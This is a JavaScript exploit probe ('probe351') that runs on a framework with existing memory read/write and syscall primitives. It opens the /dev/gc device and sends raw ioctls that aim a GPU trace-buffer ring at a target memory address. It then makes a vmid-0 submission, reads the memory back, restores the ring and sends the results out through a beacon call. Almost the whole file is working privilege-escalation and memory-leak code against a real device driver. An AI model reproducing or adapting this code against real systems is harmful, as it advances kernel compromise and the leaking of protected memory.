// probe351 — TF ring aimed at a cold page, then a real vmid-0 submission.
// R1  ioctl 0x80108128 {A=0xf800144000, size=0x4000}   (TF base -> cold page)
// R2  READ 0x40108129                                  (verify base)
// R3  ioctl 0xc010812c {pairs=&{0,0}, count=1, 0}      (clearstate patch: a
//     fenced vmid-0 submission, safe pair reg 0xa000=0)
// R4  FRAME TC read 0xf800144000 + CLOSE
// R5  READ                                             (deposit?)
// R6  restore TF base {0xff0000000, 0x20000}
const READ = 0x40108129, TFWRITE = 0x80108128, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8;
const BASE = 0xf800144000n, SIZE = 0x4000, ORI = 0xff0000000n, ORIS = 0x20000;
let P = 0, W = 0, F = 0, C = 0, ro = 0, A = 0, pairs = 0, fd = -1;
let v1 = 0, v2 = 0, sr = -2, se = -9, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframeMem(lo, hi) {
  zero(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  W = malloc(16); F = malloc(72); C = malloc(8); ro = malloc(16); A = malloc(16); pairs = malloc(8);
  for (let i = 0; i < 8; i++) { write8(C + i, 0); write8(pairs + i, 0); }
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { write64(W, BASE); write32(W + 8, SIZE); write32(W + 0xc, 0); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, TFWRITE, W], tag: 'setBase' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('readBase'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) {
    write32(A, pairs & 0xffffffff); write32(A + 4, Math.floor(pairs / 4294967296) & 0xffffffff);
    write32(A + 8, 1); write32(A + 0xc, 0);
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, 0xc010812c, A], tag: 'patch' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) { copyframeMem(TGT_LO, TGT_HI); return [FR('tcTgt'), CL('closeT'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('readTgt'), { address: t.errno_fn, args: [], tag: 'errno' }];
  write64(W, ORI); write32(W + 8, ORIS); write32(W + 0xc, 0);
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, TFWRITE, W], tag: 'restore' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { sr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 2) { v1 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { se = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 4) return false;
  if (R === 5) { v2 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P351', `fd=${fd}|set=${sr}|base=${h(v1)}|patch=${se}|tgt=${h(v2)}|e${e}`);
}
